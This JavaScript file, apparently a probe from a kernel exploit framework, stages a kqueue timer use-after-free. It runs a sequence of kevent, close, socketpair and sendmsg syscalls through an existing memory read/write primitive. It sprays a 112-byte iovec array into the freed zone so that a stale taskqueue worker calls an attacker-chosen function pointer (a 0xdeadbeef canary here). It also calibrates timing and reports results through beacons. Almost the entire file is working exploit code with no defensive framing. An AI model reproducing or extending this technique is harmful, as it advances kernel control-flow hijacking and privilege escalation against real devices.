// probe375 — EVFILT -15 UAF canary with a PERSISTENT zone-128 iovec spray.
//
// A 7-iovec sendmsg array is malloc(112) in zone 128 (hook zone). It stays
// allocated while sosend blocks on a full socket send buffer, so the stale
// taskqueue worker reads our ta_func out of a live chunk instead of a freed
// one. P375_SO_SNDTIMEO bounds the block.
//
// ta_func lives at iov[5].len (hook+0x58), which the kernel sums into
// uio_resid. iov[0].len cancels the high bits so the total is 1:
//   iov[0].len = (2^64 - ta_func + 1) mod 2^64
// iov[5].base = valid buffer, iov[6].base = ta_context.
//
// R0  kqA, kqC1, kqC2, kqD, socketpair
// R1  P375_SO_SNDBUF small, P375_SO_SNDTIMEO 200ms, fill the pair with P375_MSG_DONTWAIT
// R2  calibrate a on kqA, close kqA
// R3  burst on kqC1 + close + arm kqD (diagnostic)
// R4  poll kqD -> events prove this boot's alignment
// R5  burst on kqC2 + close + blocking sendmsg with the canary iovecs
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socketpair: 135, setsockopt: 105, sendto: 133, sendmsg: 28 };
const CLOCK_MONOTONIC = 4;
const K = 900, M = 64, BASE_NS = 100000, CAL_NS = 200000;
const P375_SOL_SOCKET = 0xffff, P375_SO_SNDBUF = 0x1001, P375_SO_SNDTIMEO = 0x1005, P375_MSG_DONTWAIT = 0x80;
const T_FUNC = 0xffffffffdeadbeefn;
const CANCEL = ((1n << 64n) - T_FUNC + 1n) & 0xffffffffffffffffn; // total resid = 1
let ch = 0, tsArr = 0, chOri = 0, evbuf = 0, tsLong = 0, clk0 = 0, clk1 = 0;
let sv = 0, iov = 0, msg = 0, sndbuf = 0, timeo = 0;
let kqA = -1, kqC1 = -1, kqC2 = -1, kqD = -1, sv0 = -1, sv1 = -1;
let calArm = -2, calCls = -2, aNs = 1000, calOk = -1;
let arm1 = -2, cls1 = -2, armD = -2, nev = -2;
let arm2 = -2, cls2 = -2, sm = -2, e5 = -1;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillBurst() {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function buildIov() {
  // iov[j] = { base, len }
  for (let j = 0; j < 7; j++) { write64(iov + j * 16, 0n); write64(iov + j * 16 + 8, 0n); }
  write64(iov + 0 * 16, ch);       write64(iov + 0 * 16 + 8, CANCEL);
  write64(iov + 5 * 16, ch);       write64(iov + 5 * 16 + 8, T_FUNC);
  write64(iov + 6 * 16, ch);       write64(iov + 6 * 16 + 8, 0n);
  // msghdr
  write64(msg + 0x00, 0n); write32(msg + 0x08, 0);
  write64(msg + 0x10, iov); write64(msg + 0x18, 7n);
  write64(msg + 0x20, 0n); write32(msg + 0x28, 0); write32(msg + 0x2c, 0);
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  chOri = malloc(M * 0x20);
  evbuf = malloc(M * 0x20);
  tsLong = malloc(16); clk0 = malloc(16); clk1 = malloc(16);
  sv = malloc(8); iov = malloc(112); msg = malloc(0x30);
  sndbuf = malloc(8); timeo = malloc(16);
  write32(sndbuf, 1024);
  write64(timeo, 0n); write64(timeo + 8, 200000n); // 200 ms
  setTs(tsLong, 99, 0n);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC1' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC2' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sv], tag: 'socketpair' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    const plan = [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P375_SOL_SOCKET, P375_SO_SNDBUF, sndbuf, 4], tag: 'sndbuf' },
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P375_SOL_SOCKET, P375_SO_SNDTIMEO, timeo, 16], tag: 'sndtimeo' }];
    for (let i = 0; i < 8; i++) plan.push({ rax: SYS.sendto, address: t.syscall_wrapper, args: [sv0, ch, 4096, P375_MSG_DONTWAIT, 0, 0], tag: 'fill' + i });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 2) {
    for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_NS));
    fillkev(ch, K, 0x1000, 0);
    for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    fillBurst();
    fillkev(chOri, M, 0x7000, tsLong);
    return [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC1, ch, K, 0, 0, 0], tag: 'arm1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqC1], tag: 'close1' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, chOri, M, 0, 0, 0], tag: 'armD' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 4) return [
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, 0], tag: 'pollD' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  // R5: canary attempt.
  fillBurst();
  buildIov();
  return [
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC2, ch, K, 0, 0, 0], tag: 'arm2' },
    { rax: SYS.close, address: t.syscall_wrapper, args: [kqC2], tag: 'close2' },
    { rax: SYS.sendmsg, address: t.syscall_wrapper, args: [sv0, msg, 0], tag: 'sendmsg' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC1 = num(v[2]); kqC2 = num(v[3]); kqD = num(v[4]);
    try { sv0 = read_uint32(read_memory(sv, 4, 's'), 0); sv1 = read_uint32(read_memory(sv + 4, 4, 's'), 0); } catch (x) {}
    return false;
  }
  if (R === 1) {
    beacon('P375S', `sv=${sv0},${sv1}`);
    return false;
  }
  if (R === 2) {
    calArm = num(v[2]); calCls = num(v[4]);
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1t = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1t - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else { calOk = 0; }
    } catch (x) { calOk = -1; }
    beacon('P375CAL', `arm=${calArm}|close=${calCls}|ok=${calOk}|a=${aNs.toFixed(2)}ns`);
    return false;
  }
  if (R === 3) {
    arm1 = num(v[1]); cls1 = num(v[2]); armD = num(v[3]);
    beacon('P375B', `kq=${kqA},${kqC1},${kqC2},${kqD}|a=${aNs.toFixed(1)}|arm1=${arm1}|close1=${cls1}|armD=${armD}`);
    return false;
  }
  if (R === 4) {
    nev = num(v[1]);
    beacon('P375D', `pollD=${nev}`);
    return false;
  }
  if (R === 5) {
    arm2 = num(v[1]); cls2 = num(v[2]); sm = num(v[3]);
    const ep = v[4]; if (ep !== null && ep !== undefined) e5 = errnoAt(ep);
    beacon('P375C', `arm2=${arm2}|close2=${cls2}|sendmsg=${sm}|errno=${e5}`);
    return false;
  }
  return false;
}
function poc_finish() {
  beacon('P375', `kq=${kqA},${kqC1},${kqC2},${kqD}|cal=${calOk}|a=${aNs.toFixed(1)}ns|burst1=${arm1},${cls1},${armD}|poll=${nev}|burst2=${arm2},${cls2}|sendmsg=${sm}|e=${e5}`);
}
